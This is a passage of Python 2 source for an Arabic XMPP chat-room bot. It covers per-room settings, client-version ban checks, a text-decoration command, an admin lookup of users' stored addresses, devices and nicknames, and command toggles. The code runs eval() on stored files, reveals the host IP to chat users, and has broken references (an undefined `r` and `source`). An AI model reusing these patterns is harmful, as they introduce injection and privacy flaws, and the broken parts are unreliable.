  if not x in MUC_AR_EN: MUC_AR_EN[x]={}   
  if 1 !=2:
   if p not in MUC_AR_EN[x]:	 
       MUC_AR_EN[x]=[p]
       write_file(MUC_AR_EN_FILE, str(MUC_AR_EN))  
   else: continue

def new23(p):
 for x in GROUPCHATS:
  if not x in MUC_FCON: MUC_FCON[x]={} 
  if not "len" in MUC_FCON[x]: MUC_FCON[x]["len"]={}   
  if 1 !=2:
   if p not in MUC_FCON[x]["len"]:	 
       MUC_FCON[x]["len"]=p
       write_file(MUC_FCONX_FILE, str(MUC_FCON))  
   else: continue


def new22(p):
 for x in GROUPCHATS:
  if not x in MUC_MSG: MUC_MSG[x]={} 
  if not "cans" in MUC_MSG[x]: MUC_MSG[x]["cans"]={}   
  if 1 !=2:
   if p not in MUC_MSG[x]["cans"]:	 
       MUC_MSG[x]["cans"]=p
       write_file(MUC_MSG_FILE, str(MUC_MSG))  
   else: continue


def new21(p):
 for x in GROUPCHATS:
  if not x in MUC_adb: MUC_adb[x]={} 
  if not "adblock" in MUC_adb[x]: MUC_adb[x]["adblock"]={}   
  if 1 !=2:
   if p not in MUC_adb[x]["adblock"]:	 
       MUC_adb[x]["adblock"]=p
       write_file(MUC_adb_FILE, str(MUC_adb))  
   else: continue

def new20(p):
 for x in GROUPCHATS:
  if not x in MUC_answer: MUC_answer[x]={} 
  if not "answer" in MUC_answer[x]: MUC_answer[x]["answer"]={}   
  if 1 !=2:
   if p not in MUC_answer[x]["answer"]:	 
       MUC_answer[x]["answer"]=p
       write_file(MUC_answer_FILE, str(MUC_answer))  
   else: continue
   
def new19(p):
 for x in GROUPCHATS:
  if not x in MUC_rep: MUC_rep[x]={} 
  if not "rep" in MUC_rep[x]: MUC_rep[x]["rep"]={}   
  if 1 !=2:
   if p not in MUC_rep[x]["rep"]:	 
       MUC_rep[x]["rep"]=p
       write_file(MUC_rep_FILE, str(MUC_rep))  
   else: continue
   
def new18(p):
 for x in GROUPCHATS:
  if not x in MUC_speed: MUC_speed[x]={} 
  if not "speed" in MUC_speed[x]: MUC_speed[x]["speed"]={}   
  if 1 !=2:
   if p not in MUC_speed[x]["speed"]:	 
       MUC_speed[x]["speed"]=p
       write_file(MUC_speed_FILE, str(MUC_speed))  
   else: continue
	
def new17(p):
 for x in GROUPCHATS:
  if not x in MUC_statusz: MUC_statusz[x]={} 
  if not "statusz" in MUC_statusz[x]: MUC_statusz[x]["statusz"]={}   
  if 1 !=2:
   if p not in MUC_statusz[x]["statusz"]:	 
       MUC_statusz[x]["statusz"]=p
       write_file(MUC_statusz_FILE, str(MUC_statusz))  
   else: continue
   	
def new16(p):
 for x in GROUPCHATS:
  if not x in MUC_statusr: MUC_statusr[x]={} 
  if not "statusr" in MUC_statusr[x]: MUC_statusr[x]["statusr"]={}   
  if 1 !=2:
   if p not in MUC_statusr[x]["statusr"]:	 
       MUC_statusr[x]["statusr"]=p
       write_file(MUC_statusr_FILE, str(MUC_statusr))  
   else: continue				
def new15(p):
 for x in GROUPCHATS:
  if not x in MUC_status: MUC_status[x]={} 
  if not "status" in MUC_status[x]: MUC_status[x]["status"]={}   
  if 1 !=2:
   if p not in MUC_status[x]["status"]:	 
       MUC_status[x]["status"]=p
       write_file(MUC_status_FILE, str(MUC_status))  
   else: continue
   	
def new14(p):
 for x in GROUPCHATS:
  if not x in MUC_nick: MUC_nick[x]={} 
  if not "nick" in MUC_nick[x]: MUC_nick[x]["nick"]={}   
  if 1 !=2:
   if p not in MUC_nick[x]["nick"]:	 
       MUC_nick[x]["nick"]=p
       write_file(MUC_nick_FILE, str(MUC_nick))  
   else: continue

def new13(p):
 for x in GROUPCHATS:
  if not x in MUC_res: MUC_res[x]={} 
  if not "res" in MUC_res[x]: MUC_res[x]["res"]={}   
  if 1 !=2:
   if p not in MUC_res[x]["res"]:	 
       MUC_res[x]["res"]=p
       write_file(MUC_res_FILE, str(MUC_res))  
   else: continue
   
def new12(p):
 for x in GROUPCHATS:
  if not x in MUC_nickr: MUC_nickr[x]={} 
  if not "nickr" in MUC_nickr[x]: MUC_nickr[x]["nickr"]={}   
  if 1 !=2:
   if p not in MUC_nickr[x]["nickr"]:	 
       MUC_nickr[x]["nickr"]=p
       write_file(MUC_nickr_FILE, str(MUC_nickr))  
   else: continue
   

def new11(p):
 for x in GROUPCHATS:
  if not x in MUC_nickz: MUC_nickz[x]={} 
  if not "nickz" in MUC_nickz[x]: MUC_nickz[x]["nickz"]={}   
  if 1 !=2:
   if p not in MUC_nickz[x]["nickz"]:	 
       MUC_nickz[x]["nickz"]=p
       write_file(MUC_nickz_FILE, str(MUC_nickz))  
   else: continue
   
def new10(p):
 for x in GROUPCHATS:
  if not x in FAST_JOIN: FAST_JOIN[x]={} 
  if not "JOIN" in FAST_JOIN[x]: FAST_JOIN[x]["JOIN"]={}   
  if 1 !=2:
   if p not in FAST_JOIN[x]["JOIN"]:	 
       FAST_JOIN[x]["JOIN"]=p
       write_file(FAST_JOIN_FILE, str(FAST_JOIN))  
   else: continue

def new9(p):
 for x in GROUPCHATS:
  if not x in MUC_FCON8: MUC_FCON8[x]={} 
  if not "len" in MUC_FCON8[x]: MUC_FCON8[x]["len"]={}   
  if 1 !=2:
   if p not in MUC_FCON8[x]["len"]:	 
       MUC_FCON8[x]["len"]=p
       write_file(MUC_FCONX8_FILE, str(MUC_FCON8))  
   else: continue
   

				
def new8(p):
 for x in GROUPCHATS:
  if not x in MUC_SPAM2: MUC_SPAM2[x]={} 
  if not "spam2" in MUC_SPAM2[x]: MUC_SPAM2[x]["spam2"]={}   
  if 1 !=2:
   if p not in MUC_SPAM2[x]["spam2"]:	 
       MUC_SPAM2[x]["spam2"]=p
       write_file(MUC_SPAM2_FILE, str(MUC_SPAM2))  
   else: continue

def new7(p):
 for x in GROUPCHATS:
  if not x in SPACE_MSGX: SPACE_MSGX[x]={} 
  if not "space" in SPACE_MSGX[x]: SPACE_MSGX[x]["space"]={}   
  if 1 !=2:
   if p not in SPACE_MSGX[x]["space"]:	 
       SPACE_MSGX[x]["space"]=p
       write_file(SPACE_MSGX_FILE, str(SPACE_MSGX))  
   else: continue

def new6(p):
 for x in GROUPCHATS:
  if not x in NONE_MSGXX: NONE_MSGXX[x]={} 
  if not "none" in NONE_MSGXX[x]: NONE_MSGXX[x]["none"]={}   
  if 1 !=2:
   if p not in NONE_MSGXX[x]["none"]:	 
       NONE_MSGXX[x]["none"]=p
       write_file(NONE_MSGXX_FILE, str(NONE_MSGXX))  
   else: continue

def new3(p):
 for x in GROUPCHATS:
  if not x in MUC_MSG9: MUC_MSG9[x]={} 
  if not "cans" in MUC_MSG9[x]: MUC_MSG9[x]["cans"]={}   
  if 1 !=2:
   if p not in MUC_MSG9[x]["cans"]:	 
       MUC_MSG9[x]["cans"]=p
       write_file(MUC_MSG9_FILE, str(MUC_MSG9))  
   else: continue	
def new4(p):  
 for x in GROUPCHATS:
  if not x in MUC_nickss: MUC_nickss[x]={} 
  if not "nickss" in MUC_nickss[x]: MUC_nickss[x]["nickss"]={}   
  if 1 !=2:
   if p not in MUC_nickss[x]["nickss"]:	 
       MUC_nickss[x]["nickss"]=p
       write_file(MUC_nickss_FILE, str(MUC_nickss))  
   else: continue	   
def new5(p):   
 for x in GROUPCHATS:
  if not x in MUC_nickzz: MUC_nickzz[x]={} 
  if not "nickzz" in MUC_nickzz[x]: MUC_nickzz[x]["nickzz"]={}   
  if 1 !=2:
   if p not in MUC_nickzz[x]["nickzz"]:	 
       MUC_nickzz[x]["nickzz"]=p
       write_file(MUC_nickzz_FILE, str(MUC_nickzz))  
   else: continue	   
   
 
   
   
import socket
def hnd_melody_new_test(type, source, parameters):
 if type == 'chat':	
  realip = socket.gethostbyname(socket.getfqdn())
  reply(type, source, realip)   
register(hnd_melody_new_test, "pres11", 0)	
#################################
##OS
Arabic2 = ['ا','ب','ت','ث','ج','ح','خ','د','ذ','ر','ز','س','ش','ص','ض','ط','ظ','ع','غ','ف','ق','ك','ل','م','ن','ه','و','ي','آ','ة','أ','إ','ئ','ء','ؤ','ى']

def banos_join_melody(g, n, r, afl, cljid):
 global BANOS
 global GBANOS 
 if not g in BANOS:
  BANOS[g]={} 
 if not g in BANOS_2:
  BANOS_2[g]={}     
 if not g in MUC_noisy:
  MUC_noisy[g]={}   
 if n == get_bot_nick(g):
  return
 else:
  packet = IQ(CLIENTS[cljid], 'get')
  q = packet.addElement('query', 'jabber:iq:version')
  packet.addCallback(version_result_banos_melody, g, n, cljid)
  reactor.callFromThread(packet.send, g+'/'+n)
 if "on" in MUC_noisy[g].keys():
  msg(cljid,g,Xnoisy[4]%(n))	  
def sss(chat,jid,resource,cljid):
  if not chat in BANOS:
   BANOS[chat]={} 
  packet = IQ(CLIENTS[cljid], 'get')
  q = packet.addElement('query', 'jabber:iq:version')
  packet.addCallback(version_result_banos_melody1,chat,jid,resource, cljid)
  reactor.callFromThread(packet.send, jid+"/"+resource)	

def version_result_banos_melody1(chat,jid,resource,cljid, x):
 if x['type'] == 'error':
  pass
 else:
  query = element2dict(x)['query']
  r = element2dict(query)
  os = str(r.get('os')) 
  u=os.split()  
  for x in BANOS[chat].keys():
 #  if x.lower() in os.lower():
     if "حجب".decode('utf8') in BANOS[chat][x].keys():
      NAWRS1[chat][jid]['os']+=1
      NAWRS1[chat][jid]['band']=os	 
      NAWRS1[chat][jid]['msg']="".join(BANOS[chat][x]["حجب".decode('utf8')].keys())	
      write_file(NAWRS1_FILE, str(NAWRS1))		  
     return  
  if " " in u[0]:
   NAWRS1[chat][jid]['os']+=1
   NAWRS1[chat][jid]['band']=os		
   NAWRS1[chat][jid]['msg']=XFiltMSG[2] 
   write_file(NAWRS1_FILE, str(NAWRS1))	   
   to_admin('تم اكتشاف برنامج مخفي :\n الروم هي | '+chat+"\nالحساب هو | "+jid+"\nالنسخة هي | "+os)    
   return    
  for x in GBANOS:    
#   if x.lower() in os.lower():
    if "حجب".decode('utf8') in GBANOS[x].keys():   
      NAWRS1[chat][jid]['os']+=1
      NAWRS1[chat][jid]['band']=os	 
      NAWRS1[chat][jid]['msg']="".join(GBANOS[x]["حجب".decode('utf8')].keys())
      write_file(NAWRS1_FILE, str(NAWRS1))		  
    return  	
  if "yes" in OS_Arabic:	
   for x in os:   
    if x in Arabic2:
     NAWRS1[chat][jid]['os']+=1
     NAWRS1[chat][jid]['band']="None"		
     NAWRS1[chat][jid]['msg']=XFiltMSG[2]
     write_file(NAWRS1_FILE, str(NAWRS1))		
     to_admin(u'تم اكتشاف برنامج باللغة العربية:\n الروم هي | '+chat+"\nالحساب هو | "+jid+"\nالنسخة هي | "+os)   
     return 	
  if len(os) < MIN_OS:
    NAWRS1[chat][jid]['os']+=1
    NAWRS1[chat][jid]['band']="(نسخة قصيرة)"		
    NAWRS1[chat][jid]['msg']="(نسخة قصيرة)"
    write_file(NAWRS1_FILE, str(NAWRS1))		 
    return 		
  if len(os) > MAX_OS:
    NAWRS1[chat][jid]['os']+=1
    NAWRS1[chat][jid]['band']="(نسخة طويلة)"		
    NAWRS1[chat][jid]['msg']="(نسخة طويلة)"
    write_file(NAWRS1_FILE, str(NAWRS1))		 
    return 	
	
def version_result_banos_melody(g, n, cljid, x):
 tt=get_true_jid(g+'/'+n)
 if x['type'] == 'error':
     pass
 else:
  #query = element2dict(x)['query']
  #r = element2dict(query)
  try:
   os = str(r.get('os'))
   version = str(r.get('version'))    
   if " yes" in NEW_BAD_OS:
    if os == "":  
      room_access88(cljid, g, get_true_jid(g+'/'+n), "نسخة ممنوعة", "outcast", "affiliation", "jid")
    elif os == "None":
     room_access88(cljid, g, get_true_jid(g+'/'+n), "نسخة ممنوعة", "outcast", "affiliation", "jid")
   
  except: pass
  for x in BANOS[g].keys():
  # if x.lower() in os.lower():
    if "فصل".decode('utf8') in BANOS[g][x].keys():
     room_access88(cljid, g, get_true_jid(g+'/'+n), "".join(BANOS[g][x]["فصل".decode('utf8')].keys()), "outcast", "affiliation", "jid")
    if "طرد".decode('utf8') in BANOS[g][x].keys():
     room_access88(cljid, g, n, "".join(BANOS[g][x]["طرد".decode('utf8')].keys()), "none", "role" , "nick")
    if "حجب".decode('utf8') in BANOS[g][x].keys():
     room_access88(cljid, g, n, "".join(BANOS[g][x]["حجب".decode('utf8')].keys()), "none", "role" , "nick")
     try:	 
      NAWRS1[g][tt]['ok']+=1
      NAWRS1[g][tt]['os']+=1 
      NAWRS1[g][tt]['band']=os	
      NAWRS1[g][tt]['msg']="".join(BANOS[g][x]["حجب".decode('utf8')].keys())
      write_file(NAWRS1_FILE, str(NAWRS1))		  
     except: pass	 
  for x in BANOS_2[g].keys():
 #  if x.lower() in version.lower():
    if "فصل".decode('utf8') in BANOS_2[g][x].keys():
     room_access88(cljid, g, get_true_jid(g+'/'+n), "".join(BANOS_2[g][x]["فصل".decode('utf8')].keys()), "outcast", "affiliation", "jid")
    if "طرد".decode('utf8') in BANOS_2[g][x].keys():
     room_access88(cljid, g, n, "".join(BANOS_2[g][x]["طرد".decode('utf8')].keys()), "none", "role" , "nick")
    if "حجب".decode('utf8') in BANOS_2[g][x].keys():
     room_access88(cljid, g, n, "".join(BANOS_2[g][x]["حجب".decode('utf8')].keys()), "none", "role" , "nick")
     try:	 
      NAWRS1[g][tt]['ok']+=1
      NAWRS1[g][tt]['os']+=1 
      NAWRS1[g][tt]['band']=os	
      NAWRS1[g][tt]['msg']="".join(BANOS_2[g][x]["حجب".decode('utf8')].keys())
      write_file(NAWRS1_FILE, str(NAWRS1))		  
     except: pass		 
	 
  for x in GBANOS:    
#   if x.lower() in os.lower():
    if "فصل".decode('utf8') in GBANOS[x].keys():
     room_access88(cljid, g, get_true_jid(g+'/'+n), "".join(GBANOS[x]["فصل".decode('utf8')].keys()), "outcast", "affiliation", "jid")
    if "طرد".decode('utf8') in GBANOS[x].keys():
     room_access88(cljid, g, n, "".join(GBANOS[x]["طرد".decode('utf8')].keys()), "none", "role" , "nick")  
    if "حجب".decode('utf8') in GBANOS[x].keys():
     room_access88(cljid, g, n, "".join(GBANOS[x]["حجب".decode('utf8')].keys()), "none", "role" , "nick") 
     try:	 
      NAWRS1[g][tt]['ok']+=1
      NAWRS1[g][tt]['os']+=1 
      NAWRS1[g][tt]['band']=os	
      NAWRS1[g][tt]['msg']="".join(GBANOS[x]["حجب".decode('utf8')].keys())
      write_file(NAWRS1_FILE, str(NAWRS1))		  
     except: pass 	 
register_join_handler(banos_join_melody)

def room_access88(cljid, g, user, msg66 , order , moder, nickx):
 packet = IQ(CLIENTS[cljid], 'set')
 query = packet.addElement('query', 'http://jabber.org/protocol/muc#admin')
 i = query.addElement('item')
 i[nickx] = user
 i[moder] = order
 i.addElement('reason').addContent(msg66)
 reactor.callFromThread(packet.send, g)    
##OS

######################################################
######################################################
#زخرفة
tpex=XEmboss[2]

newtre=XEmboss[1]

def Emboss(t, s, p):
 f=''
 if not s[1] in GROUPCHATS: return
 if not p:
  reply(t, s, s[2]+' : '+'\n'+XEmboss[3])  
 else: 
    msg='' 
    melody_r= random.choice(newtre)
    melody_r2= random.choice(newtre)
    melody_r3= random.choice(newtre)
    melody_r4= random.choice(newtre)
    melody_r5= random.choice(newtre)	
    y1=p.replace("a",tpex["a"][1]).replace("t",tpex["t"][1]).replace("b",tpex["b"][1]).replace("c",tpex["c"][1]).replace("d",tpex["d"][1]).replace("e",tpex["e"][1]).replace("f",tpex["f"][1]).replace("g",tpex["g"][1]).replace("h",tpex["h"][1]).replace("i",tpex["i"][1]).replace("j",tpex["j"][1]).replace("k",tpex["k"][1]).replace("l",tpex["l"][1]).replace("m",tpex["m"][1]).replace("n",tpex["n"][1]).replace("o",tpex["o"][1]).replace("p",tpex["p"][1]).replace("q",tpex["q"][1]).replace("r",tpex["r"][1]).replace("s",tpex["s"][1]).replace("u",tpex["u"][1]).replace("v",tpex["v"][1]).replace("w",tpex["w"][1]).replace("x",tpex["x"][1]).replace("y",tpex["y"][1]).replace("z",tpex["z"][1]).replace("1",tpex["1"][1]).replace("2",tpex["2"][1]).replace("3",tpex["3"][1]).replace("4",tpex["4"][1]).replace("5",tpex["5"][1]).replace("6",tpex["6"][1]).replace("7",tpex["7"][1]).replace("8",tpex["8"][1]).replace("9",tpex["9"][1]).replace("0",tpex["0"][1]).replace("ا",tpex["ا"][1]).replace("أ",tpex["أ"][1]).replace("ء",tpex["ء"][1]).replace("ب",tpex["ب"][1]).replace("ت",tpex["ت"][1]).replace("ث",tpex["ث"][1]).replace("ج",tpex["ج"][1]).replace("ح",tpex["ح"][1]).replace("خ",tpex["خ"][1]).replace("د",tpex["د"][1]).replace("ذ",tpex["ذ"][1]).replace("ر",tpex["ر"][1]).replace("ز",tpex["ز"][1]).replace("س",tpex["س"][1]).replace("ش",tpex["ش"][1]).replace("ص",tpex["ص"][1]).replace("ض",tpex["ض"][1]).replace("ط",tpex["ط"][1]).replace("ظ",tpex["ظ"][1]).replace("ع",tpex["ع"][1]).replace("غ",tpex["غ"][1]).replace("ف",tpex["ف"][1]).replace("ق",tpex["ق"][1]).replace("و",tpex["و"][1]).replace("ي",tpex["ي"][1]).replace("ى",tpex["ى"][1]).replace("ئ",tpex["ئ"][1]).replace("ؤ",tpex["ؤ"][1]).replace("ك",tpex["ك"][1]).replace("ل",tpex["ل"][1]).replace("م",tpex["م"][1]).replace("ن",tpex["ن"][1]).replace("ه",tpex["ه"][1])
    msg+="\n دعني اقدم لك عدة انواع من الزخرفة لعلها تعجبك : "+"\n| 1 |  "+melody_r+y1+melody_r
    y2=p.replace("t",tpex["t"][2]).replace("a",tpex["a"][2]).replace("b",tpex["b"][2]).replace("c",tpex["c"][2]).replace("d",tpex["d"][2]).replace("e",tpex["e"][2]).replace("f",tpex["f"][2]).replace("g",tpex["g"][2]).replace("h",tpex["h"][2]).replace("i",tpex["i"][2]).replace("j",tpex["j"][2]).replace("k",tpex["k"][2]).replace("l",tpex["l"][2]).replace("m",tpex["m"][2]).replace("n",tpex["n"][2]).replace("o",tpex["o"][2]).replace("p",tpex["p"][2]).replace("q",tpex["q"][2]).replace("r",tpex["r"][2]).replace("s",tpex["s"][2]).replace("u",tpex["u"][2]).replace("v",tpex["v"][2]).replace("w",tpex["w"][2]).replace("x",tpex["x"][2]).replace("y",tpex["y"][2]).replace("z",tpex["z"][2]).replace("1",tpex["1"][2]).replace("2",tpex["2"][2]).replace("3",tpex["3"][2]).replace("4",tpex["4"][2]).replace("5",tpex["5"][2]).replace("6",tpex["6"][2]).replace("7",tpex["7"][2]).replace("8",tpex["8"][2]).replace("9",tpex["9"][2]).replace("0",tpex["0"][2]).replace("ا",tpex["ا"][2]).replace("أ",tpex["أ"][2]).replace("ء",tpex["ء"][2]).replace("ب",tpex["ب"][2]).replace("ت",tpex["ت"][2]).replace("ث",tpex["ث"][2]).replace("ج",tpex["ج"][2]).replace("ح",tpex["ح"][2]).replace("خ",tpex["خ"][2]).replace("د",tpex["د"][2]).replace("ذ",tpex["ذ"][2]).replace("ر",tpex["ر"][2]).replace("ز",tpex["ز"][2]).replace("س",tpex["س"][2]).replace("ش",tpex["ش"][2]).replace("ص",tpex["ص"][2]).replace("ض",tpex["ض"][2]).replace("ط",tpex["ط"][2]).replace("ظ",tpex["ظ"][2]).replace("ع",tpex["ع"][2]).replace("غ",tpex["غ"][2]).replace("ف",tpex["ف"][2]).replace("ق",tpex["ق"][2]).replace("و",tpex["و"][2]).replace("ي",tpex["ي"][2]).replace("ى",tpex["ى"][2]).replace("ئ",tpex["ئ"][2]).replace("ؤ",tpex["ؤ"][2]).replace("ك",tpex["ك"][2]).replace("ل",tpex["ل"][2]).replace("م",tpex["م"][2]).replace("ن",tpex["ن"][2]).replace("ه",tpex["ه"][2])
    msg+="\n| 2 |  "+melody_r2+y2+melody_r2
    y3=p.replace("t",tpex["t"][3]).replace("a",tpex["a"][3]).replace("b",tpex["b"][3]).replace("c",tpex["c"][3]).replace("d",tpex["d"][3]).replace("e",tpex["e"][3]).replace("f",tpex["f"][3]).replace("g",tpex["g"][3]).replace("h",tpex["h"][3]).replace("i",tpex["i"][3]).replace("j",tpex["j"][3]).replace("k",tpex["k"][3]).replace("l",tpex["l"][3]).replace("m",tpex["m"][3]).replace("n",tpex["n"][3]).replace("o",tpex["o"][3]).replace("p",tpex["p"][3]).replace("q",tpex["q"][3]).replace("r",tpex["r"][3]).replace("s",tpex["s"][3]).replace("u",tpex["u"][3]).replace("v",tpex["v"][3]).replace("w",tpex["w"][3]).replace("x",tpex["x"][3]).replace("y",tpex["y"][3]).replace("z",tpex["z"][3]).replace("1",tpex["1"][3]).replace("2",tpex["2"][3]).replace("3",tpex["3"][3]).replace("4",tpex["4"][3]).replace("5",tpex["5"][3]).replace("6",tpex["6"][3]).replace("7",tpex["7"][3]).replace("8",tpex["8"][3]).replace("9",tpex["9"][3]).replace("0",tpex["0"][3]).replace("ا",tpex["ا"][3]).replace("أ",tpex["أ"][3]).replace("ء",tpex["ء"][3]).replace("ب",tpex["ب"][3]).replace("ت",tpex["ت"][3]).replace("ث",tpex["ث"][3]).replace("ج",tpex["ج"][3]).replace("ح",tpex["ح"][3]).replace("خ",tpex["خ"][3]).replace("د",tpex["د"][3]).replace("ذ",tpex["ذ"][3]).replace("ر",tpex["ر"][3]).replace("ز",tpex["ز"][3]).replace("س",tpex["س"][3]).replace("ش",tpex["ش"][3]).replace("ص",tpex["ص"][3]).replace("ض",tpex["ض"][3]).replace("ط",tpex["ط"][3]).replace("ظ",tpex["ظ"][3]).replace("ع",tpex["ع"][3]).replace("غ",tpex["غ"][3]).replace("ف",tpex["ف"][3]).replace("ق",tpex["ق"][3]).replace("و",tpex["و"][3]).replace("ي",tpex["ي"][3]).replace("ى",tpex["ى"][3]).replace("ئ",tpex["ئ"][3]).replace("ؤ",tpex["ؤ"][3]).replace("ك",tpex["ك"][3]).replace("ل",tpex["ل"][3]).replace("م",tpex["م"][3]).replace("ن",tpex["ن"][3]).replace("ه",tpex["ه"][3])
    msg+="\n| 3 |  "+melody_r3+y3+melody_r3
    y4=p.replace("t",tpex["t"][4]).replace("a",tpex["a"][4]).replace("b",tpex["b"][4]).replace("c",tpex["c"][4]).replace("d",tpex["d"][4]).replace("e",tpex["e"][4]).replace("f",tpex["f"][4]).replace("g",tpex["g"][4]).replace("h",tpex["h"][4]).replace("i",tpex["i"][4]).replace("j",tpex["j"][4]).replace("k",tpex["k"][4]).replace("l",tpex["l"][4]).replace("m",tpex["m"][4]).replace("n",tpex["n"][4]).replace("o",tpex["o"][4]).replace("p",tpex["p"][4]).replace("q",tpex["q"][4]).replace("r",tpex["r"][4]).replace("s",tpex["s"][4]).replace("u",tpex["u"][4]).replace("v",tpex["v"][4]).replace("w",tpex["w"][4]).replace("x",tpex["x"][4]).replace("y",tpex["y"][4]).replace("z",tpex["z"][4]).replace("1",tpex["1"][4]).replace("2",tpex["2"][4]).replace("3",tpex["3"][4]).replace("4",tpex["4"][4]).replace("5",tpex["5"][4]).replace("6",tpex["6"][4]).replace("7",tpex["7"][4]).replace("8",tpex["8"][4]).replace("9",tpex["9"][4]).replace("0",tpex["0"][4]).replace("ا",tpex["ا"][4]).replace("أ",tpex["أ"][4]).replace("ء",tpex["ء"][4]).replace("ب",tpex["ب"][4]).replace("ت",tpex["ت"][4]).replace("ث",tpex["ث"][4]).replace("ج",tpex["ج"][4]).replace("ح",tpex["ح"][4]).replace("خ",tpex["خ"][4]).replace("د",tpex["د"][4]).replace("ذ",tpex["ذ"][4]).replace("ر",tpex["ر"][4]).replace("ز",tpex["ز"][4]).replace("س",tpex["س"][4]).replace("ش",tpex["ش"][4]).replace("ص",tpex["ص"][4]).replace("ض",tpex["ض"][4]).replace("ط",tpex["ط"][4]).replace("ظ",tpex["ظ"][4]).replace("ع",tpex["ع"][4]).replace("غ",tpex["غ"][4]).replace("ف",tpex["ف"][4]).replace("ق",tpex["ق"][4]).replace("و",tpex["و"][4]).replace("ي",tpex["ي"][4]).replace("ى",tpex["ى"][4]).replace("ئ",tpex["ئ"][4]).replace("ؤ",tpex["ؤ"][4]).replace("ك",tpex["ك"][4]).replace("ل",tpex["ل"][4]).replace("م",tpex["م"][4]).replace("ن",tpex["ن"][4]).replace("ه",tpex["ه"][4])
    msg+="\n| 4 |  "+melody_r4+y4+melody_r4
    y5=p.replace("t",tpex["t"][5]).replace("a",tpex["a"][5]).replace("b",tpex["b"][5]).replace("c",tpex["c"][5]).replace("d",tpex["d"][5]).replace("e",tpex["e"][5]).replace("f",tpex["f"][5]).replace("g",tpex["g"][5]).replace("h",tpex["h"][5]).replace("i",tpex["i"][5]).replace("j",tpex["j"][5]).replace("k",tpex["k"][5]).replace("l",tpex["l"][5]).replace("m",tpex["m"][5]).replace("n",tpex["n"][5]).replace("o",tpex["o"][5]).replace("p",tpex["p"][5]).replace("q",tpex["q"][5]).replace("r",tpex["r"][5]).replace("s",tpex["s"][5]).replace("u",tpex["u"][5]).replace("v",tpex["v"][5]).replace("w",tpex["w"][5]).replace("x",tpex["x"][5]).replace("y",tpex["y"][5]).replace("z",tpex["z"][5]).replace("1",tpex["1"][5]).replace("2",tpex["2"][5]).replace("3",tpex["3"][5]).replace("4",tpex["4"][5]).replace("5",tpex["5"][5]).replace("6",tpex["6"][5]).replace("7",tpex["7"][5]).replace("8",tpex["8"][5]).replace("9",tpex["9"][5]).replace("0",tpex["0"][5]).replace("ا",tpex["ا"][5]).replace("أ",tpex["أ"][5]).replace("ء",tpex["ء"][5]).replace("ب",tpex["ب"][5]).replace("ت",tpex["ت"][5]).replace("ث",tpex["ث"][5]).replace("ج",tpex["ج"][5]).replace("ح",tpex["ح"][5]).replace("خ",tpex["خ"][5]).replace("د",tpex["د"][5]).replace("ذ",tpex["ذ"][5]).replace("ر",tpex["ر"][5]).replace("ز",tpex["ز"][5]).replace("س",tpex["س"][5]).replace("ش",tpex["ش"][5]).replace("ص",tpex["ص"][5]).replace("ض",tpex["ض"][5]).replace("ط",tpex["ط"][5]).replace("ظ",tpex["ظ"][5]).replace("ع",tpex["ع"][5]).replace("غ",tpex["غ"][5]).replace("ف",tpex["ف"][5]).replace("ق",tpex["ق"][5]).replace("و",tpex["و"][5]).replace("ي",tpex["ي"][5]).replace("ى",tpex["ى"][5]).replace("ئ",tpex["ئ"][5]).replace("ؤ",tpex["ؤ"][5]).replace("ك",tpex["ك"][5]).replace("ل",tpex["ل"][5]).replace("م",tpex["م"][5]).replace("ن",tpex["ن"][5]).replace("ه",tpex["ه"][5])
    msg+="\n| 5 |  "+melody_r5+y5+melody_r5	
    reply(t, s, s[2]+' : '+'\n'+msg)	
register(Emboss, XEmboss[0], 0)  

######################################################
######################################################
# تفاصيل
def Details3(t, s, p):
        foo=[]
        f=''		
        if "no" in DeTails:
                reply(type, source, Details2[1])
                
        else:
                if not s[1] in GROUPCHATS:
                        return
                file='rooms-data/'+s[1]+'/Details.py'
                try:
                
                        uslog1 = eval(read_file(file))
                except:
                        pass               

                if not p:
                      reply(t, s, s[2]+' : '+Details2[2])#Details2[1]  
              
                else:
                  if p in uslog1:
                   foo.append("\n♡ الالقاب الخاصة بهذا الحساب هي ♡\n")  
                   for x in uslog1[p].keys():
                    for i in uslog1[p][x].keys():
                     foo.append(""+i) 	
                   f = ''.join(foo)
                   if t in ['groupchat']:		
                    reply(t,s,s[2]+' : '+"تم ارسال البيانات الى الخاص نظرا لطول الرسالة") 
                   reply('chat', s, s[2]+' : '+"\n"+f+"\nـــــــــــــــــــــــــــــــــــــــــــــــــــــ\n\n♡ الايميل الخاص بهذا الشخص هو ♡\n"+p+"\nـــــــــــــــــــــــــــــــــــــــــــــــــــــ\n\n الجهاز الخاص بهذا الشخص هو \n"+x) 
                  else:		
                        col=1				  
                        for x in uslog1:   
                         for y in uslog1[x]:
                          for i in uslog1[x][y]:
                           if p in i:
                              foo.append("\n              ♡♡♡"+'بيانات جزء رقم '+'( '+str(col)+' )'+"♡♡♡ \n          ـــــــــــــــــــــــــــــــــــــــــــــــــــــ") 						   
                              foo.append("\n♡ الايميل الخاص بهذا الشخص هو ♡\n"+x) 		
                              col=col+1							  
                              for u in uslog1[x].keys(): 
                               foo.append("ـــــــــــــــــــــــــــــــــــــــــــــــــــــ\n\n♡ الجهاز الخاص بهذا الشخص هو ♡\n "+u+"\nـــــــــــــــــــــــــــــــــــــــــــــــــــــ\n\n♡ الالقاب الخاصة بهذا الشخص هي ♡\n") 								  
                               for yy in uslog1[x][y].keys():
                                foo.append(""+str(yy))
					   
                        f = ''.join(foo)
                        if len(f):	
                          if t in ['groupchat']:		
                           reply(t,s,s[2]+' : '+"تم ارسال البيانات الى الخاص نظرا لطول الرسالة") 						 
                          reply('chat', s, s[2]+' : '+"\n"+f)    
                        else: reply(t,s,s[2]+' : '+'\n'+Details2[3])
register(Details3, Details2[0], 20)
######################################################
######################################################
#ايقاف امر
# -*- coding: utf-8 -*-
def handler_commoff(type,s,p):
        if not s[1] in GROUPCHATS:
                reply(type, s, s[2]+' : '+Xcommo[6])
                return
        file='rooms-data/'+s[1]+'/commoff.py'
        get_commoff(s[1])
        na=[Xcommo[0],Xcommo[1]]
        if p:
                if not p in COMMAND1S:
                        reply(type, s, s[2]+' : '+Xcommo[2])
                        return
                if p in na:
                        reply(type, s, s[2]+' : '+Xcommo[3])
                        return
                if p in COMMOFF[s[1]]:
                        reply(type, s, s[2]+' : '+Xcommo[4])
                        return
                db=eval(read_file(file))
                db[p]={}
                write_file(file, str(db))
                reply(type, s, s[2]+' : '+Xcommo[5]+p)
                get_commoff(s[1])
        else:
                reply(type, s, s[2]+' : '+' | '.join(COMMOFF[s[1]].keys()))

def handler_common(type,s,p):
        if not s[1] in GROUPCHATS:
                reply(type, source, source[2]+' : '+Xcommo[6])
